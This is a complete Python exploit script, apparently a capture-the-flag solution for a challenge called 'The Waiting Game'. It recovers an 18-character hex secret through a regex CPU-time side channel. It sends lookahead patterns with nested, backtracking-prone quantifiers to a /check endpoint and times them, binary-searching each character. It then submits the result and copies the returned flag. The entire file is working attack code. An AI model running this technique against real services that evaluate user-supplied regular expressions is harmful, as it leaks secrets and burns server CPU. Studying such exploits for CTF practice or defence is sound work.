#!/usr/bin/env python3
"""Recover The Waiting Game's 18-character secret using its regex CPU-time leak."""

import argparse
import hashlib
import statistics
import subprocess
import sys
import time
from typing import Any

import requests

ALPHABET = "0123456789abcdef"
SECRET_LEN = 18
REQUEST_BUDGET = 300
SAMPLE_COUNT = 3

FAST_PATTERN = r"^(?=z)(?:[0-9a-f]+)+$"
SLOW_PATTERN = r"(?:[0-9a-f]+)+$"


class ExploitError(RuntimeError):
    pass


class Client:
    def __init__(self, base_url: str, timeout: float):
        self.base_url = base_url.rstrip("/")
        self.timeout = timeout
        self.http = requests.Session()
        self.last_remaining = None
        self.cookie_fingerprint = None
        self.check_count = 0

    def _url(self, path: str) -> str:
        return self.base_url + path

    def _post(self, path: str, body: dict[str, Any]) -> dict[str, Any]:
        last_error = None
        for attempt in range(3):
            try:
                response = self.http.post(
                    self._url(path), json=body, timeout=self.timeout
                )
                response.raise_for_status()
                return response.json()
            except requests.RequestException as exc:
                last_error = exc
                if attempt < 2:
                    print(
                        f"[!] Request failed ({exc}); retrying {attempt + 1}/2",
                        file=sys.stderr,
                        flush=True,
                    )
                    time.sleep(0.25)
        raise ExploitError(f"HTTP request failed: {last_error}")

    def check(self, pattern: str) -> tuple[float, int]:
        data = self._post("/check", {"pattern": pattern})
        if "elapsed_ms" not in data or "requests_remaining" not in data:
            raise ExploitError(f"Unexpected /check response: {data}")

        elapsed = float(data["elapsed_ms"])
        remaining = int(data["requests_remaining"])

        if self.last_remaining is not None and remaining >= self.last_remaining:
            raise ExploitError(
                "The request counter did not decrease. The Flask session is not "
                "being preserved (or the instance was restarted). Stop here: "
                "timing samples from different secrets cannot be combined. "
                f"Previous remaining={self.last_remaining}, current={remaining}."
            )

        if self.last_remaining is not None and remaining < self.last_remaining - 1:
            lost = self.last_remaining - remaining - 1
            print(
                f"[!] {lost} request(s) were consumed without a received response",
                file=sys.stderr,
                flush=True,
            )

        self.last_remaining = remaining
        self.check_count += 1

        cookie = self.http.cookies.get("session")
        if cookie:
            fingerprint = hashlib.sha256(cookie.encode()).hexdigest()[:10]
            if self.cookie_fingerprint is None:
                self.cookie_fingerprint = fingerprint
                print(f"[+] Flask session cookie acquired ({fingerprint})")
            elif fingerprint != self.cookie_fingerprint:
                raise ExploitError(
                    "The Flask session cookie changed during recovery. "
                    "The server may have restarted or switched backends."
                )

        return elapsed, remaining

    def submit(self, guess: str) -> dict[str, Any]:
        return self._post("/submit", {"guess": guess})


def sample_median(client: Client, pattern: str, count: int) -> tuple[float, list[float]]:
    values = []
    for _ in range(count):
        elapsed, _ = client.check(pattern)
        values.append(elapsed)
    return statistics.median(values), values


def calibrate(client: Client) -> tuple[float, float, float]:
    fast, fast_values = sample_median(client, FAST_PATTERN, SAMPLE_COUNT)
    slow, slow_values = sample_median(client, SLOW_PATTERN, SAMPLE_COUNT)

    if slow <= fast + 0.25:
        raise ExploitError(
            "Timing calibration failed: fast and slow patterns are not separated. "
            f"fast={fast_values}, slow={slow_values}. Check that the instance "
            "is stable and that you are using one persistent HTTP session."
        )

    threshold = fast + (slow - fast) * 0.5
    print(
        f"[+] Calibration: fast={fast_values} ms, slow={slow_values} ms, "
        f"threshold={threshold:.2f} ms, remaining={client.last_remaining}"
    )
    return fast, slow, threshold


def test_subset(
    client: Client,
    position: int,
    chars: str,
    threshold: float,
) -> tuple[bool, float, list[float]]:
    pattern = rf"^(?=.{{{position}}}[{chars}])(?:[0-9a-f]+)+$"
    values = []

    for _ in range(SAMPLE_COUNT):
        elapsed, _ = client.check(pattern)
        values.append(elapsed)

    votes = sum(value > threshold for value in values)

    if votes not in (0, SAMPLE_COUNT):
        raise ExploitError(
            f"Unstable timing at position {position + 1}, set={chars}, "
            f"samples={values}, threshold={threshold:.2f} ms. "
            "The same predicate did not produce a consistent classification. "
            "Do not submit a guessed secret. Check session continuity and retry "
            "on a fresh instance."
        )

    median = statistics.median(values)
    return votes == SAMPLE_COUNT, median, values


def copy_flag(flag: str) -> bool:
    import shutil

    xclip = shutil.which("xclip")
    if not xclip:
        return False
    try:
        subprocess.run(
            [xclip, "-selection", "clipboard"],
            input=flag,
            text=True,
            check=True,
            timeout=3,
        )
        return True
    except (subprocess.SubprocessError, OSError):
        return False


def recover(base_url: str, timeout: float) -> None:
    client = Client(base_url, timeout)

    try:
        response = client.http.get(client._url("/"), timeout=timeout)
        response.raise_for_status()
    except requests.RequestException as exc:
        raise ExploitError(f"Cannot reach {base_url}: {exc}") from exc

    print("[+] HTTP service is reachable")
    fast, slow, threshold = calibrate(client)
    recovered = ""

    for position in range(SECRET_LEN):
        candidates = list(ALPHABET)

        while len(candidates) > 1:
            middle = len(candidates) // 2
            left = candidates[:middle]
            right = candidates[middle:]

            is_left, median, samples = test_subset(
                client, position, "".join(left), threshold
            )
            candidates = left if is_left else right

            print(
                f"[.] pos={position + 1:02d} median={median:.2f} ms "
                f"samples={samples} -> {''.join(candidates)} "
                f"remaining={client.last_remaining}",
                flush=True,
            )

        recovered += candidates[0]
        print(f"[+] Prefix: {recovered}", flush=True)

        # Recalibrate every three positions to track CPU-time drift.
        if (position + 1) % 3 == 0 and position + 1 < SECRET_LEN:
            fast, slow, threshold = calibrate(client)

    print(f"[+] Recovered candidate: {recovered}")
    result = client.submit(recovered)
    print(f"[+] Submit response: {result}")

    if result.get("correct") and isinstance(result.get("flag"), str):
        flag = result["flag"]
        print(f"[+] FLAG: {flag}")
        if copy_flag(flag):
            print("[+] Flag copied to clipboard")
    else:
        print("[-] Server rejected the candidate. Do not reuse this secret on a new instance.")


def main() -> None:
    parser = argparse.ArgumentParser(
        description="Recover The Waiting Game's secret through regex CPU timing"
    )
    parser.add_argument("url", help="Instance URL, e.g. http://HOST:PORT")
    parser.add_argument("--timeout", type=float, default=8.0)
    args = parser.parse_args()

    try:
        recover(args.url, args.timeout)
    except Exception as exc:
        print(f"[-] {exc}", file=sys.stderr)
        sys.exit(1)


if __name__ == "__main__":
    main()
